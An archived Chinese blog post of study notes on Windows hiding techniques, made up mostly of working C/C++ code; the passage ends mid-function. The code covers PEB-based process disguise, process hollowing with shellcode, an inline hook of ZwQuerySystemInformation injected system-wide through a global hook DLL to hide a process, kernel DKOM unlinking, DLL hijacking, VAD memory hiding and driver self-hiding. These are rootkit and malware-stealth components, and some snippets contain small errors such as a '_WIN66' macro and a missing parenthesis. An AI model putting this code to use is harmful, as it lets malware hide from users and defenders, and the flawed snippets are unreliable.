---
title: WindowsAPI编程核心技术-隐藏技术
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/04/20/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E9%9A%90%E8%97%8F%E6%8A%80%E6%9C%AF
published_at: '2024-04-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Win内核安全
summary: WindowsAPI编程核心技术-隐藏技术进程伪装NtQueryInformationProcess123456789101112NTSTATUS WINAPI NtQueryInformationProcess( _In_
  HANDLE ProcessHandle, //要获取信息的进程句柄 _In_ PROCESS...
license: 版权归原作者所有
content_hash: sha256:f8c33785421c5b0a6788a0990fbf7a72cfe21ddc4b92a4627c1e99e1994d7e4e
---

> **原文标题**：WindowsAPI编程核心技术-隐藏技术
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/04/20/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E9%9A%90%E8%97%8F%E6%8A%80%E6%9C%AF>
> **发布日期**：2024-04-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 进程伪装

### NtQueryInformationProcess

```c++
NTSTATUS WINAPI NtQueryInformationProcess(
    _In_ HANDLE ProcessHandle,
    //要获取信息的进程句柄
    _In_ PROCESSINFOCLASS ProcessInformationClass,
    //要获取的进程信息的类型
    _Out_ PVOID ProcessInformation,
    //请求的信息
    _In_ ULONG ProcessInformationLength,
    //缓冲区大小
    _Out_opt_ PULONG ReturnLength
    //所请求信息的大小
)//返回NTSTATUS成功或错误代码
```

### PROCESS_BASIC_INFORMATION

```c++
typedef struct _PROCESS_BASIC_INFORMATION{
    PVOID Reserved1;
    PPEB PebBaseAddress; //PEB结构
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId; //系统唯一标识符
    PVOID Reserved3;
}PROCESS_BASIC_INFORMATION;
```

### 例子

先手动从ntdll.dll中获取`NtQueryInformationProcess`函数，再获取指定进程PEB。因为存在进程隔离，对其他进程的读写只能通过`ReadProcessMemory`和`WriteProcessMemory`进行实现。

```c++
#include<winternl.h>
typedef NTSTATUS(NTAPI* typedef_NtQueryInformationProcess)(
    _In_ HANDLE ProcessHandle,
    _In_ UINT ProcessInformationClass,
    _Out_ PVOID ProcessInformation,
    _In_ ULONG ProcessInformationLength,
    _Out_opt_ PULONG ReturnLengths
);
BOOL DisguiseProcess(DWORD dwProcessId, wchar_t* lpwszPath, wchar_t* lpwszCmd) {
    HANDLE hProcess = ::OpenProcess(PROCESS_ALL_ACCESS, FALSE, dwProcessId);
    if (NULL == hProcess)
        return FALSE;
    typedef_NtQueryInformationProcess NtQueryInformationProcess = NULL;
    PROCESS_BASIC_INFORMATION pbi = { 0 };
    PEB peb = { 0 };
    RTL_USER_PROCESS_PARAMETERS Param = { 0 };
    USHORT usCmdLen = 0;
    USHORT usPathLen = 0;
    NtQueryInformationProcess = (typedef_NtQueryInformationProcess)::GetProcAddress(::LoadLibrary(L"ntdll.dll"), "NtQueryInformationProcess");
    if (NULL == NtQueryInformationProcess)
        return FALSE;
    NTSTATUS status = NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL);
    if (!NT_SUCCESS(status))
        return FALSE;
    ::ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL);
    ::ReadProcessMemory(hProcess, peb.ProcessParameters, &Param, sizeof(Param), NULL);
    usCmdLen = 2 + 2 * ::wcslen(lpwszCmd);
    ::WriteProcessMemory(hProcess, Param.CommandLine.Buffer, lpwszCmd, usCmdLen, NULL);
    ::WriteProcessMemory(hProcess, &Param.CommandLine.Length, &usCmdLen, sizeof(usCmdLen), NULL);
    usPathLen = 2 + 2 * ::wcslen(lpwszPath);
    ::WriteProcessMemory(hProcess, Param.ImagePathName.Buffer, lpwszPath, usPathLen, NULL);
    ::WriteProcessMemory(hProcess, &Param.ImagePathName.Length, &usPathLen, sizeof(usPathLen), NULL);
    return TRUE;
};
```

## 傀儡进程

### GetThreadContext

获取指定线程上下文，x64用`Wow64GetThreadContext`。

```c++
BOOL WINAPI GetThreadContext(
    _In_ HANDLE hThread,
    //要检索上下文的进程
    _Inout_ LPCONTEXT lpContext
    //接收上下文
)//成功非0 失败0
```

### SetThreadContext

设定指定线程上下文，x64用`Wow64SetThreadContext`。

```c++
BOOL WINAPI SetThreadContext(
    _In_ HANDLE hThread,
    //指定线程句柄
    _In_ const CONTEXT* lpContext
    //设置上下文结构的指针
)//成功非0 失败0
```

### ResumeThread

减少线程暂停计数，递减到零时恢复线程执行。

```c++
DWORD WINAPI ResumeThread(
    _In_ HANDLE hThread
    //要重新启动线程的句柄
)//成功返回先前挂起的计数 失败(DWORD)-1
```

### 例子

修改某一进程的内存数据为shellcode，再修改EIP为该代码地址。

```c++
BOOL ReplaceProcess(WCHAR* pszFilePath, PVOID pReplaceData, DWORD dwReplaceDataSize, DWORD dwRunOffset) {
    STARTUPINFO si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    CONTEXT threadContext = { 0 };
    BOOL bRet = FALSE;
    ::RtlZeroMemory(&si, sizeof(si));
    ::RtlZeroMemory(&pi, sizeof(pi));
    ::RtlZeroMemory(&threadContext, sizeof(threadContext));
    si.cb = sizeof(si);
    bRet = ::CreateProcess(pszFilePath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);
    if (FALSE == bRet)
        return FALSE;
    LPVOID lpDestBaseAddr = ::VirtualAllocEx(pi.hProcess, NULL, dwReplaceDataSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (NULL == lpDestBaseAddr)
        return FALSE;
    bRet = ::WriteProcessMemory(pi.hProcess, lpDestBaseAddr, pReplaceData, dwReplaceDataSize, NULL);
    if (FALSE == bRet)
        return FALSE;
    threadContext.ContextFlags = CONTEXT_FULL;
    bRet = ::GetThreadContext(pi.hThread, &threadContext);
    if (FALSE == bRet)
        return FALSE;
    threadContext.Rip = (DWORD)lpDestBaseAddr + dwRunOffset; //x86就是.Eip
    bRet = ::SetThreadContext(pi.hThread, &threadContext);
    if (FALSE == bRet)
        return FALSE;
    ::ResumeThread(pi.hThread);
    return TRUE;
};
```

## 进程隐藏

若WinDBG一直打印一些无用日志，可用下列命令关闭：

```
ed nt!kd_fusion_mask 0
```

### ZwQuerySystemInformation

获取系统信息，NTDLL.DLL没有导出，用`LoadLibrary`和`GetProcAddress`手动链接，但`NtQuerySystemInformation`已经导出了。Windows 8开始这东西就没了，有一些代替的函数。

```c++
NTSTATUS WINAPI ZwQuerySystemInformation(
    _In_ SYSTEM_INFORMATION_CLASS SystemInformationClass,
    //要检索的信息类型
    _Inout_ PVOID SystemInformation,
    //接收请求的信息 缓冲区
    _In_ ULONG SystemInformationLength,
    //缓冲区大小 单位字节
    _Out_opt_ PULONG ReturnLength
    //指向写入请求信息的实际大小的位置
)//返回NTSTATUS代码 在Ntstatus.h中列出
```

当SystemInformationClass为SystemBasicInformation时，SystemInformation参数要求一个指向SYSTEM_BASIC_INFORMATION的指针。为SystemProcessInformation时函数返回一个SYSTEM_PROCESS_INFORMATION结构链表，每个结构表示一个进程信息。

### SYSTEM_PROCESS_INFORMATION

```c++
typedef struct _SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryOffset; //下一个该结构的偏移地址
    ULONG NumberOfThreads; //线程数目
    BYTE Reserved1[48];
    UNICODE_STRING ImageName; //进程名称
    KPRIORITY BasePriority; //进程优先级
    HANDLE UniqueProcessId; //进程ID
    PVOID Reserved2;
    ULONG HandleCount; //句柄数目
    ULONG SessionId; //会话ID
    PVOID Reserved3;
    SIZE_T PeakVirtualSize; //峰值虚拟内存大小
    SIZE_T VirtualSize; //当前虚拟内存大小
    ULONG Reserved4;
    SIZE_T PeakWorkingSetSize; //峰值工作集大小
    SIZE_T WorkingSetSize; //当前工作集大小
    PVOID Reserved5;
    SIZE_T QuotaPagedPoolUsage; //分页池使用配额
    PVOID Reserved6;
    SIZE_T QuotaNonPagedPoolUsage; //非分页池使用配额
    SIZE_T PagefileUsage; //进程提交的内存总量
    SIZE_T PeakPagefileUsage; //进程提交的内存总量峰值
    SIZE_T PrivatePageCount;
    LARGE_INTEGER Reserved7[6];
} SYSTEM_PROCESS_INFORMATION, *PSYSTEM_PROCESS_INFORMATION;
```

### 例子

遍历进程一般用`EnumProcesses`或`CreateToolhelp32Snapshot`来实现，这俩都用的`ZwQuerySystemInformation`来实现，所以HOOK这玩意儿就行了。这里使用Inline HOOK的方法，将`ZwQuerySystemInformation`的前几字节改为`jmp`无条件跳转到假的函数地址即可。x86要改前$5$字节，x64要改前$12$字节。别忘了备份前几字节UnHOOK的时候恢复用。

```c++
#include <winternl.h>
BYTE g_OldData32[5] = { 0 };
BYTE g_OldData64[12] = { 0 };
void HookApi(void);
void UnhookApi(void); //这玩意儿不写了 自己去写
typedef NTSTATUS(NTAPI* pfnZwQuerySystemInformation)(
    _In_ SYSTEM_INFORMATION_CLASS SystemInformationClass,
    _Inout_ PVOID SystemInformation,
    _In_ ULONG SystemInformationLength,
    _Out_opt_ PULONG ReturnLength
);
NTSTATUS CALLBACK New_ZwQuerySystemInformation(
    _In_ SYSTEM_INFORMATION_CLASS SystemInformationClass,
    _Inout_ PVOID SystemInformation,
    _In_ ULONG SystemInformationLength,
    _Out_opt_ PULONG ReturnLength
) {
    NTSTATUS status = 0;
    PSYSTEM_PROCESS_INFORMATION pCur = NULL, pPrev = NULL;
    DWORD dwHideProcessId = 1224; //要隐藏的进程PID
    UnhookApi();
    HMODULE hDll = ::GetModuleHandle(L"ntdll.dll");
    if (NULL == hDll)
        return status;
    pfnZwQuerySystemInformation ZwQuerySystemInformation = (pfnZwQuerySystemInformation)::GetProcAddress(hDll, "ZwQuerySystemInformation");
    if (NULL == ZwQuerySystemInformation)
        return status;
    status = ZwQuerySystemInformation(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);
    if (NT_SUCCESS(status) && 5 == SystemInformationClass) { //NT_SUCCESS 即为>=0成功 status这时应为0
        pCur = (PSYSTEM_PROCESS_INFORMATION)SystemInformation;
        while (TRUE) {
            if (dwHideProcessId == (DWORD)pCur->UniqueProcessId)
                if (0 == pCur->NextEntryOffset)
                    pPrev->NextEntryOffset = 0;
                else
                    pPrev->NextEntryOffset += pCur->NextEntryOffset; //将目标进程从遍历列表中卸下
            else
                pPrev = pCur;
            if (0 == pCur->NextEntryOffset)
                break;
            pCur = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)pCur + pCur->NextEntryOffset);
        };
    };
    HookApi();
    return status;
};
void HookApi(void) {
    HMODULE hDll = ::GetModuleHandle(L"ntdll.dll");
    if (NULL == hDll)
        return;
    pfnZwQuerySystemInformation ZwQuerySystemInformation = (pfnZwQuerySystemInformation)::GetProcAddress(hDll, "ZwQuerySystemInformation");
    if (NULL == ZwQuerySystemInformation)
        return;
    #ifndef _WIN66 //x86架构
        BYTE pData[5] = { 0xE9,0,0,0,0 }; //jmp $+xxx
        DWORD dwOffset = (DWORD)New_ZwQuerySystemInformation - (DWORD)ZwQuerySystemInformation - 5;
        ::RtlCopyMemory(&pData[1], &dwOffset, sizeof(dwOffset));
        ::RtlCopyMemory(g_OldData32, ZwQuerySystemInformation, sizeof(pData)); //备份
    #else //x64架构
        BYTE pData[12] = { 0x48,0xB8,0,0,0,0,0,0,0,0,0xFF,0xE0}; //mov rax,xxx;jmp rax
        ULONGLONG ullOffset = (ULONGLONG)New_ZwQuerySystemInformation;
        ::RtlCopyMemory(&pData[2], &ullOffset, sizeof(ullOffset);
        ::RtlCopyMemory(g_OldData64, ZwQuerySystemInformation, sizeof(g_OldData64));
    #endif
    DWORD dwOldProtect = 0;
    ::VirtualProtect(ZwQuerySystemInformation, sizeof(pData), PAGE_EXECUTE_READWRITE, &dwOldProtect);
    ::RtlCopyMemory(ZwQuerySystemInformation, pData, sizeof(pData));
    ::VirtualProtect(ZwQuerySystemInformation, sizeof(pData), dwOldProtect, &dwOldProtect);
    return;
};
```

下面通过Windows钩子方式实现，但为了实现进程隐藏必须HOOK所有进程对该函数调用，这里选择安装全局消息钩子WH_GETMESSAGE将实现HOOK功能的DLL注入每个线程。全局消息钩子必须创建DLL，导出安装和卸载全局消息钩子函数。

DLL头文件：

```c++
#pragma once
#ifdef DLL_EXPORT
    #define DLL_API       extern "C" __declspec(dllexport)
#else
    #define DLL_API       extern "C" __declspec(dllimport)
#endif
// 导出函数
DLL_API BOOL InstallHook(int idHook, DWORD dwThreadId, DWORD dwProcessId);
DLL_API BOOL UninstallHook();
```

DLL源代码：

```c++
#include <Windows.h>
#include <winternl.h>
#define DLL_EXPORT
#include "HookZwQuerySystemInformation.h"
#pragma data_seg(".Shared")
    DWORD g_dwProcessIdHide = -1;
#pragma data_seg()
#pragma comment(linker, "/SECTION:.Shared,RWS")
// ZwQuerySystemInformation函数指针
typedef NTSTATUS(NTAPI* pfnZwQuerySystemInformation)(SYSTEM_INFORMATION_CLASS SystemInformationClass,PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength);
// 全局变量
HINSTANCE g_hMod;
HHOOK g_hHook;
BYTE g_bDataJmp32[5] = { 0 };
BYTE g_bDataJmp64[12] = { 0 };
// 消息钩子函数
LRESULT CALLBACK GetMsgProc(int nCode, WPARAM wParam, LPARAM lParam);
// Hook ZwQuerySystemInformation
BOOL SetJmp();
// UnHook ZwQuerySystemInformation
BOOL ResetJmp();
// 自定义函数，对原ZwQuerySystemInformation函数获取到的进程信息列表进行处理
NTSTATUS NTAPI HookZwQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass,PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength);
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
        case DLL_PROCESS_ATTACH: {
            g_hMod = hModule;
            SetJmp();
            break;
        };
        case DLL_THREAD_ATTACH: {};
        case DLL_THREAD_DETACH: {
            break;
        };
        case DLL_PROCESS_DETACH: {
            ResetJmp();
            break;
        };
    };
    return TRUE;
};
// 导出函数
BOOL InstallHook(int idHook, DWORD dwThreadId, DWORD dwProcessId) {
    if (!g_hHook) {
        g_hHook = SetWindowsHookEx(idHook, GetMsgProc, g_hMod, dwThreadId);
        if (!g_hHook)
            return FALSE;
        g_dwProcessIdHide = dwProcessId;
    };
    return TRUE;
};
BOOL UninstallHook() {
    if (g_hHook)
        if (!UnhookWindowsHookEx(g_hHook))
            return FALSE;
    g_hHook = NULL;
    return TRUE;
};
// 内部函数
LRESULT CALLBACK GetMsgProc(int nCode, WPARAM wParam, LPARAM lParam) {
    return CallNextHookEx(NULL, nCode, wParam, lParam);
};
BOOL SetJmp() {
    pfnZwQuerySystemInformation ZwQuerySystemInformation = NULL;
    DWORD dwOldProtect;
    ZwQuerySystemInformation = (pfnZwQuerySystemInformation)GetProcAddress(GetModuleHandle(TEXT("ntdll.dll")), "ZwQuerySystemInformation");
#ifndef _WIN64
    BYTE bDataJmp[5] = { 0xE9, 0x00, 0x00, 0x00, 0x00 };
    *(PINT_PTR)(bDataJmp + 1) = (INT_PTR)HookZwQuerySystemInformation - (INT_PTR)ZwQuerySystemInformation - 5;
    // 保存ZwQuerySystemInformation函数的前5个字节
    memcpy_s(g_bDataJmp32, sizeof(g_bDataJmp32), ZwQuerySystemInformation, sizeof(bDataJmp));
#else
    BYTE bDataJmp[12] = { 0x48, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xE0 };
    *(PINT_PTR)(bDataJmp + 2) = (INT_PTR)HookZwQuerySystemInformation;
    // 保存ZwQuerySystemInformation函数的前12个字节
    memcpy_s(g_bDataJmp64, sizeof(g_bDataJmp64), ZwQuerySystemInformation, sizeof(bDataJmp));
#endif
    // 修改页面保护属性，写入Jmp数据
    VirtualProtect(ZwQuerySystemInformation, sizeof(bDataJmp), PAGE_EXECUTE_READWRITE, &dwOldProtect);
    memcpy_s(ZwQuerySystemInformation, sizeof(bDataJmp), bDataJmp, sizeof(bDataJmp));
    VirtualProtect(ZwQuerySystemInformation, sizeof(bDataJmp), dwOldProtect, &dwOldProtect);
    return TRUE;
};
BOOL ResetJmp() {
    pfnZwQuerySystemInformation ZwQuerySystemInformation = NULL;
    DWORD dwOldProtect;
    ZwQuerySystemInformation = (pfnZwQuerySystemInformation)GetProcAddress(GetModuleHandle(TEXT("ntdll.dll")), "ZwQuerySystemInformation");
#ifndef _WIN64
    VirtualProtect(ZwQuerySystemInformation, sizeof(g_bDataJmp32), PAGE_EXECUTE_READWRITE, &dwOldProtect);
    memcpy_s(ZwQuerySystemInformation, sizeof(g_bDataJmp32), g_bDataJmp32, sizeof(g_bDataJmp32));
    VirtualProtect(ZwQuerySystemInformation, sizeof(g_bDataJmp32), dwOldProtect, &dwOldProtect);
#else
    VirtualProtect(ZwQuerySystemInformation, sizeof(g_bDataJmp64), PAGE_EXECUTE_READWRITE, &dwOldProtect);
    memcpy_s(ZwQuerySystemInformation, sizeof(g_bDataJmp64), g_bDataJmp64, sizeof(g_bDataJmp64));
    VirtualProtect(ZwQuerySystemInformation, sizeof(g_bDataJmp64), dwOldProtect, &dwOldProtect);
#endif
    return TRUE;
};
NTSTATUS NTAPI HookZwQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass, PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength) {
    pfnZwQuerySystemInformation ZwQuerySystemInformation = NULL;
    NTSTATUS status = -1;
    PSYSTEM_PROCESS_INFORMATION pCur = NULL, pPrev = NULL;
    ZwQuerySystemInformation = (pfnZwQuerySystemInformation)GetProcAddress(GetModuleHandle(TEXT("ntdll.dll")), "ZwQuerySystemInformation");
    // 因为首先需要执行原ZwQuerySystemInformation函数，所以先恢复函数首部数据
    ResetJmp();
    status = ZwQuerySystemInformation(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);
    if (NT_SUCCESS(status) && SystemInformationClass == SystemProcessInformation) {
        pCur = pPrev = (PSYSTEM_PROCESS_INFORMATION)SystemInformation;
        while (TRUE) {
            // 如果是要隐藏的进程
            if ((DWORD)pCur->UniqueProcessId == g_dwProcessIdHide) {
                if (pCur->NextEntryOffset == 0)
                    pPrev->NextEntryOffset = 0;
                else
                    pPrev->NextEntryOffset += pCur->NextEntryOffset;
            }
            else
                pPrev = pCur;
            if (pCur->NextEntryOffset == 0)
                break;
            pCur = (PSYSTEM_PROCESS_INFORMATION)((LPBYTE)pCur + pCur->NextEntryOffset);
        };
    };
    // Hook ZwQuerySystemInformation
    SetJmp();
    return status;
};
```

调用程序：

```c++
#include <windows.h>
#include "HookZwQuerySystemInformation.h"
#include "resource.h"
#pragma comment(lib, "HookZwQuerySystemInformation.lib")
// 函数声明
INT_PTR CALLBACK DialogProc(HWND hwndDlg, UINT uMsg, WPARAM wParam, LPARAM lParam);
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    DialogBoxParam(hInstance, MAKEINTRESOURCE(IDD_MAIN), NULL, DialogProc, NULL);
    return 0;
};
INT_PTR CALLBACK DialogProc(HWND hwndDlg, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    DWORD dwProcessId;
    switch (uMsg) {
        case WM_COMMAND: {
            switch (LOWORD(wParam)) {
                case IDC_BTN_INSTALLHOOK: {
                    dwProcessId = GetDlgItemInt(hwndDlg, IDC_EDIT_PROCESSID, NULL, FALSE);
                    InstallHook(WH_GETMESSAGE, 0, dwProcessId);
                    break;
                };
                case IDC_BTN_UNINSTALLHOOK: {
                    UninstallHook();
                    break;
                };
                case IDCANCEL: {
                    UninstallHook();
                    EndDialog(hwndDlg, 0);
                    break;
                };
            };
            return TRUE;
        };
    };
    return FALSE;
};
```

### 内核DKOM法

该法不确定Windows 10上能不能用。EPROCESS结构中的ActiveProcessLinks成员将各个进程的EPROCESS结构体连接成双向链表，`ZwQuerySystemInformation`就这么实现的，所以这里对该成员摘链。关闭驱动后需要手动还原，否则可能蓝屏。操作不好容易发现，还只能欺骗进程管理器。

```c++
#include <ntifs.h>
#define PROCESS_ACTIVE_PROCESS_LINKS_OFFSET 0x188
NTKERNELAPI NTSTATUS PsLookupProcessByProcessId(HANDLE ProcessId, PEPROCESS *Process);
NTKERNELAPI CHAR* PsGetProcessImageFileName(PEPROCESS Process);
VOID UnDriver(PDRIVER_OBJECT driver){
}
PEPROCESS GetProcessObjectByName(char *name){
    SIZE_T temp;
    for (temp = 100; temp<10000; temp += 4){
        NTSTATUS status;
        PEPROCESS ep;
        status = PsLookupProcessByProcessId((HANDLE)temp, &ep);
        if (NT_SUCCESS(status)){
            char *pn = PsGetProcessImageFileName(ep);
            if (_stricmp(pn, name) == 0)
            return ep;
        }
    }
    return NULL;
}
VOID RemoveListEntry(PLIST_ENTRY ListEntry){
    KIRQL OldIrql;
    OldIrql = KeRaiseIrqlToDpcLevel();
    if (ListEntry->Flink != ListEntry &&ListEntry->Blink != ListEntry &&ListEntry->Blink->Flink == ListEntry &&ListEntry->Flink->Blink == ListEntry){
        ListEntry->Flink->Blink = ListEntry->Blink;
        ListEntry->Blink->Flink = ListEntry->Flink;
        ListEntry->Flink = ListEntry;
        ListEntry->Blink = ListEntry;
    }
    KeLowerIrql(OldIrql);
}
// 隐藏指定进程(会蓝屏)
BOOLEAN HideProcessB(PUCHAR pszHideProcessName){
    PEPROCESS pFirstEProcess = NULL, pEProcess = NULL;
    ULONG ulOffset = 0;
    HANDLE hProcessId = NULL;
    PUCHAR pszProcessName = NULL;
    // 获取相应偏移大小
    ulOffset = PROCESS_ACTIVE_PROCESS_LINKS_OFFSET;
    if (0 == ulOffset)
        return FALSE;
    // 获取当前进程结构对象
    pFirstEProcess = PsGetCurrentProcess();
    pEProcess = pFirstEProcess;
    // 开始遍历枚举进程
    do{
        // 从 EPROCESS 获取进程 PID
        hProcessId = PsGetProcessId(pEProcess);
        // 从 EPROCESS 获取进程名称
        pszProcessName = PsGetProcessImageFileName(pEProcess);
        // 隐藏指定进程
        if (0 == _stricmp(pszProcessName, pszHideProcessName)){
            // 摘链
            RemoveEntryList((PLIST_ENTRY)((PUCHAR)pEProcess + ulOffset));
            break;
        }
        // 根据偏移计算下一个进程的 EPROCESS
        pEProcess = (PEPROCESS)((PUCHAR)(((PLIST_ENTRY)((PUCHAR)pEProcess + ulOffset))->Flink) - ulOffset);
    } while (pFirstEProcess != pEProcess);
    return TRUE;
}
NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath){
    PEPROCESS PRoc = NULL;
    PRoc = GetProcessObjectByName("calc.exe");
    // 摘除结构中的calc.exe 实现驱动隐藏计算器
    RemoveListEntry((PLIST_ENTRY)((ULONG64)PRoc + PROCESS_ACTIVE_PROCESS_LINKS_OFFSET));
    DriverObject->DriverUnload = UnDriver;
    return STATUS_SUCCESS;
}
```

## DLL劫持

先劫持DLL，使程序调用假DLL，执行后再转发给真正的DLL完成原工作。

了解一下就行，实战用AheadLibEx一键生成。

进入x64时代后，x86的DLL路径会被自动从“C:\Windows\System32”重定向到“C:\Windows\SysWOW64”目录。

### DLL函数转发

这里演示劫持VERSION.DLL文件，因为这个导出函数较少。

#### 直接转发

将原VERSION.DLL重命名为OLD_VERSION.DLL，然后通过编译指令直接转发：

```c++
#pragma comment(linker,"/EXPORT:GetFileVersionInfoA=OLD_VERSION.GetFileVersionInfoA")
//太多了不写了
```

#### WINAPI 动态调用转发

这个方法在x64下不好使，`__declspec(naked)`和`__asm`关键字在x64下不被支持。

```c++
#pragma comment(linker,"/EXPORT:GetFileVersionInfoA=_DG_GetFileVersionInfoA,@1") //1是导出表序号
//太多了也不写了
PVOID GetFunctionAddress(const char* pszFunctionName) {
    PVOID pAddr = NULL;
    HMODULE hDll = NULL;
    WCHAR szDllPath[MAX_PATH] = L"C:\\Windows\\System32\\VERSION.dll";
    hDll = ::LoadLibrary(szDllPath);
    if (NULL == hDll)
        return NULL;
    pAddr = ::GetProcAddress(hDll, pszFunctionName);
    ::FreeLibrary(hDll);
    return pAddr;
};
extern "C" void __declspec(naked) DG_GetFileVersionInfoA() {
    GetFunctionAddress("GetFileVersionInfoA");
    __asm jmp eax
};
//太多了也不写了
```

## VAD隐藏R3内存

EPROCESS中VadRoot成员是个存放进程内存块的树结构，可以将某块内存的上一个节点的EndingVpn指向下一个节点的EndingVpn，类似于摘链。

先获取俩内存地址：

```c++
#include <iostream>
#include <Windows.h>
int main(int argc, char *argv[]){
    LPVOID p1 = VirtualAlloc(NULL, 0x10000, MEM_COMMIT, PAGE_READWRITE);
    LPVOID p2 = VirtualAlloc(NULL, 0x10000, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    std::cout << "address = " << p1 << std::endl;
    std::cout << "address2 = " << p2 << std::endl;
    getchar();
    return 0;
}
```

隐藏方法：

```c++
PMMVAD p1 = vad_enum((PMMVAD)VadRoot, 0x3a0); // 遍历第一个结点
PMMVAD p2 = vad_enum((PMMVAD)VadRoot, 0x3b0); // 遍历找到第二个结点
if (p1 && p2)
    p1->EndingVpn = p2->EndingVpn; // 将第二个结点完全隐藏起来
```

WinDBG中的Start和End字段需要乘以0x1000，即一个页面大小，才得到真正地址。代码略。

## DKOM进程摘链隐藏

```c++
#include <ntifs.h>
#define PROCESS_ACTIVE_PROCESS_LINKS_OFFSET 0x2f0
NTKERNELAPI NTSTATUS PsLookupProcessByProcessId(HANDLE ProcessId, PEPROCESS* Process);
NTKERNELAPI CHAR* PsGetProcessImageFileName(PEPROCESS Process);
VOID UnDriver(PDRIVER_OBJECT driver){
}
PEPROCESS GetProcessObjectByName(char* name){
    SIZE_T temp;
    for (temp = 100; temp < 10000; temp += 4){
        NTSTATUS status;
        PEPROCESS ep;
        status = PsLookupProcessByProcessId((HANDLE)temp, &ep);
        if (NT_SUCCESS(status)){
            char* pn = PsGetProcessImageFileName(ep);
            if (_stricmp(pn, name) == 0)
                return ep;
        }
    }
    return NULL;
}
// 隐藏进程
VOID HideProcess(PLIST_ENTRY ListEntry){
    KIRQL OldIrql;
    OldIrql = KeRaiseIrqlToDpcLevel();
    if (ListEntry->Flink != ListEntry && ListEntry->Blink != ListEntry &&ListEntry->Blink->Flink == ListEntry && ListEntry->Flink->Blink == ListEntry){
        ListEntry->Flink->Blink = ListEntry->Blink;
        ListEntry->Blink->Flink = ListEntry->Flink;
        ListEntry->Flink = ListEntry;
        ListEntry->Blink = ListEntry;
    }
    KeLowerIrql(OldIrql);
}
NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath){
    PEPROCESS PRoc = NULL;
    PRoc = GetProcessObjectByName("C32Asm.exe");
    // 摘除结构中的C32Asm.exe实现驱动隐藏
    HideProcess((PLIST_ENTRY)((ULONG64)PRoc +PROCESS_ACTIVE_PROCESS_LINKS_OFFSET));
    DriverObject->DriverUnload = UnDriver;
    return STATUS_SUCCESS;
}
```

## 驱动无痕隐藏自身

思路是找到`MiProcessLoaderEntry`入口地址，该函数用于将驱动信息加入链表或移除链表。如：

```c++
MiProcessLoaderEntry(pDriverObject->DriverSection, 1); //添加
MiProcessLoaderEntry(pDriverObject->DriverSection, 0); //移除
```

寻找方法为：

1. 寻找`MmUnloadSystemImage`函数地址，可通过`MmGetSystemRoutineAddress`函数得到。
2. 在`MmUnloadSystemImage`里面寻找`MiUnloadSystemImage`函数地址。
3. 在`MiUnloadSystemImage`里面继续寻找`MiProcessLoaderEntry`即可。

下面先找`MiUnloadSystemImage`和`MiProcessLoaderEntry`的地址：

```c++
#include <ntddk.h>
#include <ntstrsafe.h>
typedef NTSTATUS(__fastcall* MiProcessLoaderEntry)(PVOID pDriverSection, BOOLEAN bLoad);
// 取出指定函数地址
PVOID GetProcAddress(WCHAR* FuncName){
    UNICODE_STRING u_FuncName = { 0 };
    PVOID ref = NULL;
    RtlInitUnicodeString(&u_FuncName, FuncName);
    ref = MmGetSystemRoutineAddress(&u_FuncName);
    if (ref != NULL)
        return ref;
    return ref;
}
// 特征定位 MiUnloadSystemImage
ULONG64 GetMiUnloadSystemImageAddress(){
    // 在MmUnloadSystemImage函数中搜索的Code
    /*
    kd> uf MmUnloadSystemImage
    fffff801`37943512 83caff     or   edx,0FFFFFFFFh
    fffff801`37943515 488bcf     mov   rcx,rdi
    fffff801`37943518 488bd8     mov   rbx,rax
    fffff801`3794351b e860b4ebff   call  nt!MiUnloadSystemImage
    (fffff801`377fe980)
    */
    CHAR MmUnloadSystemImage_Code[] = "\x83\xCA\xFF"  // or   edx, 0FFFFFFFFh
        "\x48\x8B\xCF"                 // mov   rcx, rdi
        "\x48\x8B\xD8"                 // mov   rbx, rax
        "\xE8";                    // call nt!MiUnloadSystemImage(fffff801`377fe980)
    ULONG_PTR MmUnloadSystemImageAddress = 0;
    ULONG_PTR MiUnloadSystemImageAddress = 0;
    ULONG_PTR StartAddress = 0;
    MmUnloadSystemImageAddress =(ULONG_PTR)GetProcAddress(L"MmUnloadSystemImage");
    if (MmUnloadSystemImageAddress == 0)
        return 0;
    // 在MmUnloadSystemImage中搜索特征码寻找MiUnloadSystemImage
    StartAddress = MmUnloadSystemImageAddress;
    while (StartAddress < MmUnloadSystemImageAddress + 0x500){
